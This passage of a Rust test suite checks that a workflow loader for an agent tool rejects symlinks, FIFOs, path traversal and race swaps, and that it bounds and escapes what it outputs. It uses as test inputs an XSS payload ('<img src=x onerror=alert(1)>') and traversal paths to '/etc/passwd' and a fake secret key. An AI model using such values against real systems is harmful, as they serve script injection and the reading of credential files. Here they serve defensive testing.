            "Use /memo for the memos, then `/box-ops`. Run scripts/check.sh and /Users/x/y; see {{jobdir}}/PLAN.json, (/review:deep) and /tidy.",
            &mut out,
        );
        assert_eq!(
            out.into_iter().collect::<Vec<_>>(),
            ["box-ops", "memo", "review:deep", "tidy"]
        );
        // (the review's samples: after a character of CJK writing a call; a name followed by / or by . and more of a
        // name a path; a name without a letter, a piece of an address, a path in quotes no call)
        for (text, calls) in [
            ("先用/memo查", &["memo"][..]),
            ("先用 /memo 查", &["memo"]),
            ("「/memo」与（/box-ops）", &["box-ops", "memo"]),
            ("**/memo**", &["memo"]),
            (
                "run /code-review:code-review now",
                &["code-review:code-review"],
            ),
            ("ask /memo: then /tidy.", &["memo", "tidy"]),
            ("Never write to /tmp/x.", &[]),
            ("/README.md first", &[]),
            ("see `/etc/hosts`", &[]),
            ("1 /2 of it", &[]),
            ("https://x/memo", &[]),
            ("a/memo", &[]),
            ("/v1.2 and /-x", &[]),
        ] {
            let mut out = std::collections::BTreeSet::new();
            calls_in(text, &mut out);
            assert_eq!(out.into_iter().collect::<Vec<_>>(), calls, "{text}");
        }
        assert_eq!(skill_rule("Skill(memo)"), Some("memo".into()));
        assert_eq!(skill_rule("Skill(box-ops:*)"), Some("box-ops".into()));
        assert_eq!(skill_rule("Skill(review *)"), Some("review".into()));
        assert_eq!(skill_rule("Bash(cargo test:*)"), None);
        assert_eq!(skill_rule("Skill"), None);
    }

    /// The page of every workflow (`Files::every`), over folders of the test's own: what the program ships, the
    /// person's own, a project's own; a file with a fault, one that is no workflow, one too large, a link in a
    /// repository, and more files than are looked at.
    #[test]
    fn every_workflow_of_every_layer_is_looked_at_bounded_and_with_its_faults() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = std::fs::canonicalize(tmp.path()).unwrap();
        let at = |p: &str| dir.join(p).to_string_lossy().into_owned();
        let put = |p: &str, text: &str| {
            let f = dir.join(p);
            std::fs::create_dir_all(f.parent().unwrap()).unwrap();
            std::fs::write(f, text).unwrap();
        };
        let skills = r#""skills": {"plan": "plan.md", "piece": "piece.md", "back": "back.md", "accept": "accept.md"}"#;
        // what the program ships: two, with their four skills
        for (n, extra) in [
            ("build", ""),
            ("lean", r#", "steps": {"piece": {"model": "sonnet"}}"#),
        ] {
            put(
                &format!("here/teams/workflows/{n}.json"),
                &format!(r#"{{"name": "N {n}", {skills}{extra}}}"#),
            );
        }
        for s in ["plan", "piece", "back", "accept"] {
            put(
                &format!("here/teams/skills/{s}.md"),
                &format!("You do the {s} step. Then more."),
            );
        }
        // the person's own: one that takes the place of a shipped one, one with a fault and a skill of its own that
        // calls on an agent's skill, one that is no workflow, one too large to be read
        put(
            "own/workflows/lean.json",
            &format!(r#"{{"name": "Mine", {skills}}}"#),
        );
        put(
            "own/workflows/careful.json",
            r#"{"name": "小心", "name_en": "Careful", "skills": {"plan": "plan.md", "piece": "careful.md", "back": "back.md", "accept": "accept.md"},
                    "agent": {"mode": "acceptEdits", "deny": ["WebSearch"], "allow": ["Skill(box-ops)"]}, "steps": {"plan": {"model": "opus", "effort": "high"}},
                    "rules": ["Do not use /deploy; ask /memo first."], "inputs": [{"name": "ticket", "label_en": "Ticket", "required": true, "x": {"y": 1}}],
                    "defaults": {"n": 2, "check": "make test", "more": {"y": 1}}, "tries": 3}"#,
        );
        put(
            "own/skills/careful.md",
            "---\ndescription: One careful piece\n---\nDo {{id}}; call /review when done. 先用/memo查。Never write to /tmp/x or /README.md.",
        );
        // (one with a fault: given by its names and its faults only, whatever else it says)
        put(
            "own/workflows/rough.json",
            &format!(
                r#"{{"name": "Rough", {skills}, "agent": {{"mode": "bypassPermissions"}}, "rules": ["Use /memo."],
                     "defaults": {{"n": "<img src=x onerror=alert(1)>"}}, "n_max": "<b>x</b>",
                     "inputs": [{{"name": "q", "label": {{"x": 1}}, "about": ["<i>arr</i>"]}}]}}"#
            ),
        );
        put("own/workflows/draft.json", "{not json");
        put("own/workflows/noskills.json", r#"{"name": "x"}"#);
        put(
            "own/workflows/huge.json",
            &" ".repeat(LOOK_MAX as usize + 1),
        );
        // a project's own: one right, one whose skill is not there, a link to a file elsewhere
        let repo = at("app");
        put(
            "app/.sturnus/teams/workflows/ours.json",
            &format!(r#"{{"name": "Ours", {skills}}}"#),
        );
        put(
            "app/.sturnus/teams/skills/plan.md",
            "Plan it the project's way.",
        );
        put(
            "app/.sturnus/teams/workflows/gap.json",
            r#"{"skills": {"plan": "nowhere.md", "piece": "piece.md", "back": "back.md", "accept": "accept.md"}}"#,
        );
        put(
            "far/secret.json",
            &format!(r#"{{"name": "Far", {skills}}}"#),
        );
        std::os::unix::fs::symlink(
            dir.join("far/secret.json"),
            dir.join("app/.sturnus/teams/workflows/linked.json"),
        )
        .unwrap();
        // a repository whose folder of workflows is a link: not listed at all; one with none
        put("elsewhere/workflows/x.json", &format!(r#"{{{skills}}}"#));
        std::fs::create_dir_all(dir.join("lib/.sturnus")).unwrap();
        std::os::unix::fs::symlink(dir.join("elsewhere"), dir.join("lib/.sturnus/teams")).unwrap();
        std::fs::create_dir_all(dir.join("plain")).unwrap();

        let files = Files {
            own: at("own"),
            here: at("here"),
        };
        let projects: Vec<(String, String, String)> = [
            ("m-app", "App", "app"),
            ("m-lib", "Lib", "lib"),
            ("m-plain", "Plain", "plain"),
        ]
        .iter()
        .map(|(m, t, r)| (m.to_string(), t.to_string(), at(r)))
        .collect();
        let v = files.every(&projects);
        let groups = v["groups"].as_array().unwrap();
        assert_eq!(
            groups
                .iter()
                .map(|g| (
                    g["from"].as_str().unwrap(),
                    g["matter"].as_str().unwrap_or("")
                ))
                .collect::<Vec<_>>(),
            [
                ("shipped", ""),
                ("own", ""),
                ("project", "m-app"),
                ("project", "m-lib")
            ]
        );
        // (a repository whose folder of workflows lies under a link: its group, with no workflow, says so)
        assert_eq!(
            (&groups[3]["flows"], &groups[3]["why"], &groups[3]["title"]),
            (&json!([]), &json!("link"), &json!("Lib"))
        );
        assert!(groups[2].get("why").is_none());
        let ids = |g: &Value| {
            g["flows"]
                .as_array()
                .unwrap()
                .iter()
                .map(|f| f["id"].as_str().unwrap().to_string())
                .collect::<Vec<_>>()
        };
        assert_eq!(ids(&groups[0]), ["build", "lean"]);
        assert_eq!(
            ids(&groups[1]),
            ["careful", "draft", "huge", "lean", "noskills", "rough"]
        );
        assert_eq!(ids(&groups[2]), ["gap", "linked", "ours"]);
        let of = |g: usize, id: &str| {
            groups[g]["flows"]
                .as_array()
                .unwrap()
                .iter()
                .find(|f| f["id"] == id)
                .unwrap()
                .clone()
        };
        // what the program ships: right, its steps and skills; the one of the person's name used in its place said so
        let build = of(0, "build");
        assert_eq!(
            (
                &build["faults"],
                &build["key"],
                &build["covered"],
                &build["file"]
            ),
            (
                &json!([]),
                &json!("shipped:build"),
                &Value::Null,
                &json!(at("here/teams/workflows/build.json"))
            )
        );
        assert_eq!(build["step_list"].as_array().unwrap().len(), 4);
        assert_eq!(
            (
                &build["step_list"][0]["skill"],
                &build["step_list"][0]["skill_file"],
                &build["step_list"][0]["about"],
                &build["step_list"][0]["agent"]
            ),
            (
                &json!("plan.md"),
                &json!(at("here/teams/skills/plan.md")),
                &json!("You do the plan step."),
                &json!("claude")
            )
        );
        assert_eq!(of(0, "lean")["covered"], "own");
        assert_eq!(of(0, "lean")["step_list"][1]["model"], "sonnet");
        // the person's own: its faults as the form says them, its steps as they are started, what it calls on
        let careful = of(1, "careful");
        assert_eq!(careful["faults"], json!([]), "{careful}");
        let plan = &careful["step_list"][0];
        assert_eq!(
            (
                &plan["model"],
                &plan["effort"],
                &plan["mode"],
                &plan["deny"],
                &plan["allow"]
            ),
            (
                &json!("opus"),
                &json!("high"),
                &json!("acceptEdits"),
                &json!(["WebSearch"]),
                &json!(["Skill(box-ops)"])
            )
        );
        assert_eq!(
            (
                &careful["step_list"][1]["skill_file"],
                &careful["step_list"][1]["about"]
            ),
            (
                &json!(at("own/skills/careful.md")),
                &json!("One careful piece")
            )
        );
        assert_eq!(
            (
                &careful["step_list"][2]["starts"],
                &careful["step_list"][2]["model"]
            ),
            (&json!(false), &json!(""))
        );
        // (what it calls on: its skill's /review and /memo, the skill its tools allow; not what its rule names, nor a
        // path)
        assert_eq!(careful["calls"], json!(["box-ops", "memo", "review"]));
        assert_eq!(
            (
                &careful["tries"],
                &careful["max_pieces"],
                &careful["rules"],
                &careful["inputs"],
                &careful["defaults"]
            ),
            (
                &json!(3),
                &json!(12),
                &json!(["Do not use /deploy; ask /memo first."]),
                &json!([{"name": "ticket", "label_en": "Ticket", "required": true}]),
                &json!({"n": 2, "check": "make test"})
            )
        );
        // one with a fault: its id, file, names and faults, and nothing else of what its file says
        let rough = of(1, "rough");
        let keys = |c: &Value| c.as_object().unwrap().keys().cloned().collect::<Vec<_>>();
        assert_eq!(
            keys(&rough),
            ["id", "from", "key", "file", "name", "name_en", "faults"],
            "{rough}"
        );
        assert_eq!(rough["name"], "Rough");
        assert_eq!(rough["faults"].as_array().unwrap().len(), 5, "{rough}");
        assert!(!rough.to_string().contains("<"), "{rough}");
        assert_eq!(
            of(1, "draft")["faults"],
            json!(["not a workflow that can be read (a JSON object with \"skills\")"])
        );
        assert_eq!(
            of(1, "noskills")["faults"][0],
            "skills is not an object (plan, piece, back, accept: a skill file each)"
        );
        // too large to be shown here: no fault (the team's form reads it whole), its id and file
        let huge = of(1, "huge");
        assert_eq!(
            keys(&huge),
            ["id", "from", "key", "file", "faults", "too_large"],
            "{huge}"
        );
        assert_eq!(
            (&huge["faults"], &huge["too_large"]),
            (&json!([]), &json!(true))
        );
        // a project's own: its skill before the person's and the shipped; one not there a fault; a link not read
        let ours = of(2, "ours");
        assert_eq!(
            (
                &ours["key"],
                &ours["matter"],
                &ours["project"],
                &ours["repo"],
                &ours["faults"]
            ),
            (
                &json!("project:m-app:ours"),
                &json!("m-app"),
                &json!("App"),
                &json!(repo),
                &json!([])
            )
        );
        assert_eq!(ours["step_list"][0]["about"], "Plan it the project's way.");
        assert_eq!(
            ours["step_list"][1]["skill_file"],
            json!(at("here/teams/skills/piece.md"))
        );
        let gap = of(2, "gap");
        assert_eq!(gap["faults"], json!(["no skill file for the step plan"]));
        assert!(gap.get("step_list").is_none(), "{gap}");
        let linked = of(2, "linked");
        assert!(
            linked["faults"][0]
                .as_str()
                .unwrap()
                .starts_with("it is a link")
                && linked.get("name").is_none()
                && !linked.to_string().contains("Far"),
            "{linked}"
        );

        // skills too long together: said as the form says it, without reading more than is needed to know it
        put("own/skills/long.md", &"x".repeat(TEXTS_MAX + 1));
        put(
            "own/workflows/long.json",
            r#"{"skills": {"plan": "long.md", "piece": "piece.md", "back": "back.md", "accept": "accept.md"}}"#,
        );
        // more files than are looked at: the rest counted, not read
        for i in 0..LOOK_MOST {
            put(&format!("own/workflows/z{i:03}.json"), "{}");
        }
        let v = files.every(&[]);
        let own = &v["groups"][1];
        assert_eq!(own["flows"].as_array().unwrap().len(), LOOK_MOST);
        assert_eq!(own["more"], json!(7));
        let long = own["flows"]
            .as_array()
            .unwrap()
            .iter()
            .find(|f| f["id"] == "long")
            .unwrap();
        assert_eq!(
            long["faults"],
            json!([format!(
                "its skills are too long together ({TEXTS_MAX} characters at most)"
            )])
        );
        // (nothing was written anywhere)
        assert!(
            !dir.join("own/teams").exists()
                && !dir.join("app/.sturnus/teams/workflows/build.json").exists()
        );
    }

    /// A file of a repository's, read where the page or the team's form reads it, is never read through a link, even
    /// one put in its place after it was found (`file_at`), nor is a pipe of its name waited on: what is read is a
    /// plain file. The person's own folder may hold links, as their settings do.
    #[test]
    fn a_link_put_in_a_file_s_place_is_not_read_through_nor_is_a_pipe_waited_on() {
        let tmp = tempfile::tempdir().unwrap();
        let d = std::fs::canonicalize(tmp.path()).unwrap();
        let p = |n: &str| d.join(n).to_string_lossy().into_owned();
        std::fs::write(d.join("secret"), "SECRET").unwrap();
        std::fs::create_dir_all(d.join("r/.sturnus/teams/skills")).unwrap();
        std::fs::create_dir_all(d.join("own/skills")).unwrap();
        std::fs::write(d.join("r/.sturnus/teams/skills/plain.md"), "plain").unwrap();
        let base = p("r/.sturnus/teams");
        let at = file_at("project", &base, "skills", "plain.md").unwrap();
        assert!(at.in_repo() && at.path == p("r/.sturnus/teams/skills/plain.md"));
        assert_eq!(at.read(100), Some(Ok(b"plain".to_vec())));
        assert_eq!(at.read(3), Some(Err(())));
        // (a link put in its place after it was found: not read through)
        std::fs::remove_file(d.join("r/.sturnus/teams/skills/plain.md")).unwrap();
        std::os::unix::fs::symlink(d.join("secret"), d.join("r/.sturnus/teams/skills/plain.md"))
            .unwrap();
        assert_eq!(at.read(100), None);
        assert!(file_at("project", &base, "skills", "plain.md").is_none());
        // (the person's own: where its link leads)
        std::os::unix::fs::symlink(d.join("secret"), d.join("own/skills/link.md")).unwrap();
        let own = file_at("own", &p("own"), "skills", "link.md").unwrap();
        assert_eq!(own.read(100), Some(Ok(b"SECRET".to_vec())));
        // (a pipe, of either: not waited on; a folder: not read)
        for f in ["r/.sturnus/teams/skills/pipe.md", "own/skills/pipe.md"] {
            let c = std::ffi::CString::new(p(f)).unwrap();
            assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o600) }, 0);
        }
        let pipe = At {
            path: p("r/.sturnus/teams/skills/pipe.md"),
            repo: Some((base.clone(), "skills".into(), "pipe.md".into())),
        };
        assert_eq!(pipe.read(100), None);
        assert_eq!(read_upto(&p("own/skills/pipe.md"), 100), None);
        assert_eq!(read_upto(&p("own"), 100), None);
    }

    /// The review's probe of the page of every workflow over repositories that link out at every depth of their
    /// folders, to a skill file and to a workflow file, hold pipes of both kinds' names, a folder named as a file and
    /// names that are no names: nothing of where a link points is in the answer, and nothing holds it.
    #[test]
    fn nothing_a_repository_links_to_is_read_and_nothing_it_holds_is_waited_on() {
        let tmp = tempfile::tempdir().unwrap();
        let t = std::fs::canonicalize(tmp.path()).unwrap();
        let at = |p: &str| t.join(p).to_string_lossy().into_owned();
        let w = |p: &str, s: &str| {
            let f = t.join(p);
            std::fs::create_dir_all(f.parent().unwrap()).unwrap();
            std::fs::write(f, s).unwrap();
        };
        let fifo = |p: &str| {
            let c = std::ffi::CString::new(at(p)).unwrap();
            assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o600) }, 0);
        };
        let link = |to: &str, p: &str| {
            std::fs::create_dir_all(t.join(p).parent().unwrap()).unwrap();
            std::os::unix::fs::symlink(t.join(to), t.join(p)).unwrap();
        };
        let sk = r#""skills": {"plan": "plan.md", "piece": "piece.md", "back": "back.md", "accept": "accept.md"}"#;
        w("secret/id_key", "SECRET-KEY. more.");
        w(
            "secret/teams/workflows/stolen.json",
            &format!(r#"{{"name": "STOLEN", {sk}}}"#),
        );
        w("secret/teams/skills/plan.md", "SECRET-SKILL. more.");
        // a: links to files, pipes, a folder named as a file, names that are no names
        w(
            "a/.sturnus/teams/workflows/dots.json",
            r#"{"skills": {"plan": "..", "piece": "/etc/passwd", "back": "../../secret/id_key", "accept": "."}}"#,
        );
        w(
            "a/.sturnus/teams/workflows/linkskill.json",
            r#"{"skills": {"plan": "lk.md", "piece": "fifo.md", "back": "x", "accept": "x"}}"#,
        );
        link("secret/id_key", "a/.sturnus/teams/skills/lk.md");
        fifo("a/.sturnus/teams/skills/fifo.md");
        fifo("a/.sturnus/teams/workflows/pipe.json");
        link(
            "secret/teams/workflows/stolen.json",
            "a/.sturnus/teams/workflows/lnk.json",
        );
        std::fs::create_dir_all(t.join("a/.sturnus/teams/workflows/dir.json")).unwrap();
        w(
            "a/.sturnus/teams/workflows/we\"ird <n>.json",
            r#"{"skills": {}}"#,
        );
        // b: its teams folder a link; c: its .sturnus; d: its workflows; e: its skills
        std::fs::create_dir_all(t.join("b/.sturnus")).unwrap();
        link("secret/teams", "b/.sturnus/teams");
        std::fs::create_dir_all(t.join("c")).unwrap();
        link("secret", "c/.sturnus");
        std::fs::create_dir_all(t.join("d/.sturnus/teams")).unwrap();
        link("secret/teams/workflows", "d/.sturnus/teams/workflows");
        w("e/.sturnus/teams/workflows/x.json", &format!("{{{sk}}}"));
        link("secret/teams/skills", "e/.sturnus/teams/skills");

        let files = Files {
            own: at("own"),
            here: at("here"),
        };
        let projects: Vec<(String, String, String)> = ["a", "b", "c", "d", "e"]
            .iter()
            .map(|n| (format!("m-{n}"), n.to_string(), at(n)))
            .collect();
        let v = files.every(&projects);
        let s = v.to_string();
        assert!(!s.contains("SECRET") && !s.contains("STOLEN"), "{s}");
        let groups = v["groups"].as_array().unwrap();
        assert_eq!(
            groups
                .iter()
                .map(|g| (
                    g["matter"].as_str().unwrap_or(""),
                    g["why"].as_str().unwrap_or("")
                ))
                .collect::<Vec<_>>(),
            [
                ("", ""),
                ("", ""),
                ("m-a", ""),
                ("m-b", "link"),
                ("m-c", "link"),
                ("m-d", "link"),
                ("m-e", "")
            ]
        );
        let fault = |g: usize, id: &str| -> Vec<String> {
            let f = groups[g]["flows"]
                .as_array()
                .unwrap()
                .iter()
                .find(|f| f["id"] == id)
                .unwrap_or_else(|| panic!("{id}: {s}"));
            assert!(f.get("step_list").is_none(), "{f}");
            f["faults"]
                .as_array()
                .unwrap()
                .iter()
                .map(|x| x.as_str().unwrap().to_string())
                .collect()
        };
        assert_eq!(fault(2, "pipe"), ["not a file that can be read"]);
        assert_eq!(fault(2, "dir"), ["not a file that can be read"]);
        assert!(fault(2, "lnk")[0].starts_with("it is a link"));
        assert!(fault(2, "we\"ird <n>")[0].starts_with("its name can have only"));
        assert_eq!(
            fault(2, "linkskill"),
            [
                "no skill file for the step plan",
                "no skill file for the step piece",
                "no skill file for the step back",
                "no skill file for the step accept"
            ]
        );
        assert_eq!(fault(2, "dots").len(), 4);
        assert_eq!(fault(6, "x")[0], "no skill file for the step plan");
    }

    /// The review's probe of what one repository can make the answer cost: hundreds of files of about 1 MiB, each with
    /// a rule of 1,000,000 characters, and skill files as large as a job keeps; then a hundred that are right, each
    /// with as much as a file may say and an `about` of 700,000 characters. The answer, as the deck writes it, stays
    /// within ANSWER_MAX: a file with a fault given without its rules, every text at most SHOWN_MAX characters, and
    /// what is past FULL_MAX given short, saying so.
    #[test]
    fn what_one_repository_can_make_the_answer_cost_is_bounded() {
        let tmp = tempfile::tempdir().unwrap();
        let t = std::fs::canonicalize(tmp.path()).unwrap();
        let at = |p: &str| t.join(p).to_string_lossy().into_owned();
        let w = |p: &str, s: &str| {
            let f = t.join(p);
            std::fs::create_dir_all(f.parent().unwrap()).unwrap();
            std::fs::write(f, s).unwrap();
        };
        let rule = "R".repeat(1_000_000);
        for i in 0..120 {
            w(
                &format!("f/.sturnus/teams/workflows/w{i:03}.json"),
                &format!(
                    r#"{{"skills": {{"plan": "sa.md", "piece": "sb.md", "back": "sc.md", "accept": "sd.md"}}, "rules": ["{rule}"]}}"#
                ),
            );
        }
        for s in ["a", "b", "c", "d"] {
            w(
                &format!("f/.sturnus/teams/skills/s{s}.md"),
                &"x".repeat(1_600_000),
            );
        }
        let long = "中".repeat(INPUT_MAX);
        let inputs: Vec<Value> = (0..INPUTS_MOST)
            .map(|i| json!({"name": format!("in{i}"), "label": long, "label_en": long, "about": long, "about_en": long, "default": long}))
            .collect();
        let tools: Vec<String> = (0..TOOLS_MOST)
            .map(|i| format!("Bash({i:02} {})", "y".repeat(TOOL_MAX - 10)))
            .collect();
        for i in 0..100 {
            let f = json!({
                "name": format!("G {i}"), "about": "a".repeat(700_000),
                "skills": {"plan": "plan.md", "piece": "piece.md", "back": "back.md", "accept": "accept.md"},
                "inputs": inputs, "agent": {"allow": tools, "deny": tools},
            });
            w(
                &format!("g/.sturnus/teams/workflows/g{i:03}.json"),
                &f.to_string(),
            );
        }
        for s in STEPS {
            w(&format!("g/.sturnus/teams/skills/{s}.md"), "Do it.");
        }
        let files = Files {
            own: String::new(),
            here: at("here"),
        };
        let keys = |c: &Value| c.as_object().unwrap().keys().cloned().collect::<Vec<_>>();
        // the files with a fault: each its id, file, names and faults, none of its rule; those past LOOK_MOST counted;
        // those past what one answer reads (each of about 1 MB, the first with its first skill), listed unread
        let start = std::time::Instant::now();
        let (v, read) = files.every_read(&[("m-f".into(), "f".into(), at("f"))]);
        let took = start.elapsed();
        let written = crate::py::dumps(&v, false).len();
        eprintln!("every: {took:?}, {written} bytes, {read} bytes read");
        assert!(
            written <= ANSWER_MAX && read <= READ_MOST,
            "{written} {read}"
        );
        assert_eq!(
            (&v["groups"][2]["matter"], &v["groups"][2]["more"]),
            (&json!("m-f"), &json!(20))
        );
        let f = v["groups"][2]["flows"].as_array().unwrap().clone();
        assert_eq!(f.len(), LOOK_MOST);
        let (looked, unread): (Vec<&Value>, Vec<&Value>) =
            f.iter().partition(|c| c.get("unread").is_none());
        assert!(
            looked.len() > 50 && looked.len() < 64 && !unread.is_empty(),
            "{}",
            looked.len()
        );
        for c in &looked {
            assert_eq!(
                keys(c),
                [
                    "id", "from", "key", "file", "name", "name_en", "faults", "matter", "project",
                    "repo"
                ]
            );
            assert!(c.to_string().len() < 2000, "{c}");
        }
        for c in &unread {
            assert_eq!(
                keys(c),
                [
                    "id", "from", "key", "file", "unread", "matter", "project", "repo"
                ]
            );
            assert_eq!(c["unread"], UNREAD_LINE);
        }
        assert_eq!(
            f[0]["faults"],
            json!([
                format!(
                    "rules is a list of at most {RULES_MOST} rules, each one line of at most {RULE_MAX} characters"
                ),
                format!("its skills are too long together ({TEXTS_MAX} characters at most)")
            ])
        );
        // the files that are right: the first in full, each text at most SHOWN_MAX characters; then short, unread
        let v = files.every(&[("m-g".into(), "g".into(), at("g"))]);
        assert!(crate::py::dumps(&v, false).len() <= ANSWER_MAX);
        let g = v["groups"][2]["flows"].as_array().unwrap().clone();
        let (full, short): (Vec<&Value>, Vec<&Value>) =
            g.iter().partition(|c| c.get("partial").is_none());
        assert!(
            !full.is_empty() && !short.is_empty() && full.len() + short.len() == 100,
            "{} {}",
            full.len(),
            short.len()
        );
        assert_eq!(v["unlisted"], json!(0));
        for c in &full {
            let about = c["about"].as_str().unwrap();
            assert!(about.chars().count() == SHOWN_MAX && about.ends_with('…'));
            assert_eq!(c["inputs"].as_array().unwrap().len(), INPUTS_MOST);
            assert_eq!(c["inputs"][0]["label"], json!(long));
            assert_eq!(
                c["step_list"][0]["allow"].as_array().unwrap().len(),
                TOOLS_MOST
            );
        }
        for (c, i) in short.iter().zip(full.len()..) {
            assert_eq!(
                keys(c),
                [
                    "id", "from", "key", "file", "partial", "matter", "project", "repo"
                ]
            );
            assert_eq!(
                (&c["id"], &c["partial"], &c["key"]),
                (
                    &json!(format!("g{i:03}")),
                    &json!(SHORT_LINE),
                    &json!(format!("project:m-g:g{i:03}"))
                )
            );
        }

        // past ANSWER_MAX: counted, not given (many repositories, each by a title of 150,000 characters)
        for n in ["h1", "h2"] {
            w(
                &format!("h/.sturnus/teams/workflows/{n}.json"),
                r#"{"name": "H", "skills": {"plan": "plan.md", "piece": "piece.md", "back": "back.md", "accept": "accept.md"}}"#,
            );
        }
        let many: Vec<(String, String, String)> = (0..40)
            .map(|k| (format!("m-h{k}"), "T".repeat(150_000), at("h")))
            .collect();
        let v = files.every(&many);
        let written = crate::py::dumps(&v, false).len();
        let given: usize = v["groups"]
            .as_array()
            .unwrap()
            .iter()
            .map(|g| g["flows"].as_array().unwrap().len())
            .sum();
        assert!(written <= ANSWER_MAX, "{written}");
        assert!(v["unlisted"].as_u64().unwrap() > 0, "{}", v["unlisted"]);
        assert_eq!(given + v["unlisted"].as_u64().unwrap() as usize, 40 * 2);
    }

    /// A file with a fault is given by its names and faults, each at most SHOWN_MAX characters, and at most SHOWN_FAULTS
    /// faults with how many more there are: a file can say as many wrong things as it holds, each as long.
    #[test]
    fn a_file_s_names_and_faults_are_given_bounded() {
        let tmp = tempfile::tempdir().unwrap();
        let d = std::fs::canonicalize(tmp.path()).unwrap();
        let mut agent = Map::new();
        for i in 0..40 {
            agent.insert(format!("{i:02}{}", "k".repeat(3000)), json!(1));
        }
        let f = json!({"name": "名".repeat(5000), "name_en": "n", "skills": {}, "agent": agent});
        std::fs::create_dir_all(d.join("own/workflows")).unwrap();
        std::fs::write(d.join("own/workflows/many.json"), f.to_string()).unwrap();
        let files = Files {
            own: d.join("own").to_string_lossy().into_owned(),
            here: d.join("here").to_string_lossy().into_owned(),
        };
        let v = files.every(&[]);
        let c = &v["groups"][1]["flows"][0];
        let name = c["name"].as_str().unwrap();
        assert!(
            name.chars().count() == SHOWN_MAX && name.ends_with('…'),
            "{name}"
        );
        let faults = c["faults"].as_array().unwrap();
        assert_eq!(faults.len(), SHOWN_FAULTS + 1);
        assert!(
            faults
                .iter()
                .all(|f| f.as_str().unwrap().chars().count() <= SHOWN_MAX)
        );
        // (forty keys not known, each said with its name of 3,000 characters; the four steps without a skill file)
        let first = faults[0].as_str().unwrap();
        assert!(
            first.starts_with("agent.00k") && first.ends_with('…'),
            "{first}"
        );
        assert_eq!(faults[SHOWN_FAULTS], "and 14 more");
    }

    // ---------- the second review's probes, turned round ----------

    /// Swaps the names A and B at once, each a folder or a link: neither name is ever missing (macOS).
    #[cfg(target_os = "macos")]
    fn swap(a: &std::ffi::CStr, b: &std::ffi::CStr) -> bool {
        // SAFETY: both end in a NUL.
        unsafe { libc::renamex_np(a.as_ptr(), b.as_ptr(), libc::RENAME_SWAP) == 0 }
    }

    /// The same on Linux (`renameat2` with RENAME_EXCHANGE).
    #[cfg(target_os = "linux")]
    fn swap(a: &std::ffi::CStr, b: &std::ffi::CStr) -> bool {
        // SAFETY: both end in a NUL; the call takes two folders' descriptors, two names and its flags.
        unsafe {
            libc::syscall(
                libc::SYS_renameat2,
                libc::AT_FDCWD,
                a.as_ptr(),
                libc::AT_FDCWD,
                b.as_ptr(),
                libc::RENAME_EXCHANGE,
            ) == 0
        }
    }

    /// Where there is no such call: nothing is swapped, and the probes say so.
    #[cfg(not(any(target_os = "macos", target_os = "linux")))]
    fn swap(_: &std::ffi::CStr, _: &std::ffi::CStr) -> bool {
        false
    }

    /// What `race` saw: how many tries, in how many something from outside the repository was read, in how many the
    /// link was found in the folder's place, and in how many the folder itself was read.
    #[derive(Debug, Default)]
    struct Raced {
        tries: usize,
        outside: usize,
        link: usize,
        inside: usize,
    }

    /// TRY again and again (for STURNUS_RACE_SECONDS, 2 by default, and on until a try has found the link and one the
    /// folder, five times as long at most) while the folder DIR and a link LINK (to a folder outside the repository)
    /// take turns at DIR's name, each swap atomic. TRY says of each try whether it read
    /// anything of outside, found the link where the folder was, and read the folder. None where nothing can be
    /// swapped so.
    fn race(
        dir: &std::path::Path,
        link: &std::path::Path,
        mut try_once: impl FnMut() -> (bool, bool, bool),
    ) -> Option<Raced> {
        let a = std::ffi::CString::new(dir.to_string_lossy().as_bytes()).unwrap();
        let b = std::ffi::CString::new(link.to_string_lossy().as_bytes()).unwrap();
        if !swap(&a, &b) || !swap(&a, &b) {
            eprintln!("no atomic swap of two names here: the race is not run");
            return None;
        }
        let secs: u64 = std::env::var("STURNUS_RACE_SECONDS")
            .ok()
            .and_then(|s| s.parse().ok())
            .unwrap_or(2);
        let stop = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
        let halt = stop.clone();
        let swapper = std::thread::spawn(move || {
            let mut n = 0u64;
            while !halt.load(std::sync::atomic::Ordering::Relaxed) {
                assert!(swap(&a, &b));
                n += 1;
            }
            // (the folder back at its name)
            if n % 2 == 1 {
                assert!(swap(&a, &b));
            }
            n
        });
        let mut r = Raced::default();
        let start = std::time::Instant::now();
        // (on until both the link and the folder were found at the name, five times as long at most)
        while start.elapsed().as_secs() < secs
            || ((r.link == 0 || r.inside == 0) && start.elapsed().as_secs() < 5 * secs)
        {
            let (outside, link, inside) = try_once();
            r.tries += 1;
            r.outside += usize::from(outside);
            r.link += usize::from(link);
            r.inside += usize::from(inside);
        }
        stop.store(true, std::sync::atomic::Ordering::Relaxed);
        let swaps = swapper.join().unwrap();
        eprintln!("race over {}: {swaps} swaps, {r:?}", dir.display());
        Some(r)
    }

    /// A repository's folder of workflows swapped for a link to a folder outside it, again and again while the page
    /// reads (the review saw a file outside shown so): nothing outside is ever read, however many tries, for the page
    /// and for the team's form. The race did happen: some answers found the link (and said so), some the folder.
    #[test]
    fn a_folder_of_workflows_swapped_for_a_link_while_read_shows_nothing_outside() {
        let tmp = tempfile::tempdir().unwrap();
        let t = std::fs::canonicalize(tmp.path()).unwrap();
        let w = |p: &str, s: &str| {
            let f = t.join(p);
            std::fs::create_dir_all(f.parent().unwrap()).unwrap();
            std::fs::write(f, s).unwrap();
        };
        let sk = r#""skills": {"plan": "plan.md", "piece": "plan.md", "back": "plan.md", "accept": "plan.md"}"#;
        for i in 0..100 {
            w(
                &format!("outside/c{i:03}.json"),
                &format!(r#"{{"name": "SECRET-FROM-OUTSIDE", {sk}}}"#),
            );
            w(
                &format!("r/.sturnus/teams/workflows/c{i:03}.json"),
                &format!(r#"{{"name": "inside", {sk}}}"#),
            );
        }
        w("r/.sturnus/teams/skills/plan.md", "Plan it.");
        let dir = t.join("r/.sturnus/teams/workflows");
        let link = t.join("r/.sturnus/teams/workflows.link");
        std::os::unix::fs::symlink(t.join("outside"), &link).unwrap();
        let files = Files {
            own: String::new(),
            here: t.join("here").to_string_lossy().into_owned(),
        };
        let repo = t.join("r").to_string_lossy().into_owned();
        let projects = vec![("m".to_string(), "r".to_string(), repo.clone())];
        // the page
        let Some(page) = race(&dir, &link, || {
            let v = files.every(&projects);
            let s = v.to_string();
            let g = &v["groups"][2];
            (
                s.contains("SECRET"),
                g["why"] == "link"
                    || s.contains("it is a link")
                    || s.contains("not a file that can be read"),
                s.contains("\"inside\""),
            )
        }) else {
            return;
        };
